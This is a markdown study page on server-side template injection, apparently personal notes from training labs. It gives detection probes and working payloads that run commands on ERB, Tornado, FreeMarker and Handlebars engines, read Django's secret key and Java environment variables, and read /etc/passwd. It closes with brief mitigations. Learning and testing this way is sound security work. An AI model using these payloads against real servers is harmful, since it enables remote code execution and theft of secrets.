[Home](../README.md) / [All topics](README.md) / Injection

# Server-side template injection (SSTI)

> **In plain words:** Input becomes part of the page's blueprint and runs on the server.

**On this page:** [What it is](#what-it-is) · [Method](#method) · [Lab techniques](#lab-techniques) · [List environment variables (Java)](#list-environment-variables-java) · [Mitigation](#mitigation)

## What it is

Templates fill pages with data. For example, one template shows "Hello Zeeshan" to one user and "Hello Ali" to another.

- **Safe:** the name is passed to the template as data.
- **Unsafe:** the name is joined into the template itself. An attacker can then enter template code, and the server runs it.

## Method

1. **Detect:** enter a calculation and look for `49` in the reply. Check both plain text and code contexts:

```text
{{7*7}}
${7*7}
#{7*7}
<%= 7*7 %>
```

2. **Identify:** find the template engine from error messages or by comparing which test works.
3. **Exploit:** use the documentation or a known payload for that engine.

## Lab techniques

### 1. Basic (ERB, Ruby)

1. Click **View details**. A message appears in the URL.
2. Replace it with `<%= 7*7 %>`. The page shows `49`.
3. Run a command, then use the same method to delete `morale.txt`:

```text
<%= system("id") %>
```

### 2. Code context (Tornado, Python)

1. Choose a preferred name. The request contains `user.name`.
2. Post a comment to see where the name appears.
3. Send an invalid value. The error reveals Tornado.
4. Close the existing expression with `}}` and add your own:

```text
}}{% import os %}{{os.system('pwd')}}
```

### 3. Using documentation (FreeMarker, Java)

1. Edit a template and enter an invalid expression. The error reveals FreeMarker.
2. Look up a payload that runs commands:

```text
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```

### 4. Unknown language with a known exploit (Handlebars)

1. Send test characters in the message. The error reveals Handlebars.
2. Use the public payload, URL-encoded:

```text
wrtz{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### 5. Reading secrets (Django)

1. An invalid expression reveals Django.
2. Use `{% debug %}` to list the available variables.
3. Read the secret key:

```text
{{ settings.SECRET_KEY }}
```

### 6. Sandboxed environment (FreeMarker)

1. The `Execute` class is blocked, so look for another payload. I found one on HackTricks.
2. It returns the file as numbers. Convert the ASCII codes to text.

### 7. Custom exploit

1. Upload an invalid avatar. The error reveals `user.setAvatar()`.
2. Change the preferred name value to read a file through your avatar:

```text
user.setAvatar('/etc/passwd','image/jpg')
```

3. Load your avatar to see the file.
4. `user.gdprDelete()` then deletes the file set as the avatar.

## List environment variables (Java)

```text
${T(java.lang.System).getenv()}
```

## Mitigation

- Use templates without logic where possible.
- Do not let users edit or submit templates.
- Pass user input as data only.

---

Previous: [HTML injection](15-html-injection.md) | Next: [CRLF injection](17-crlf-injection.md)
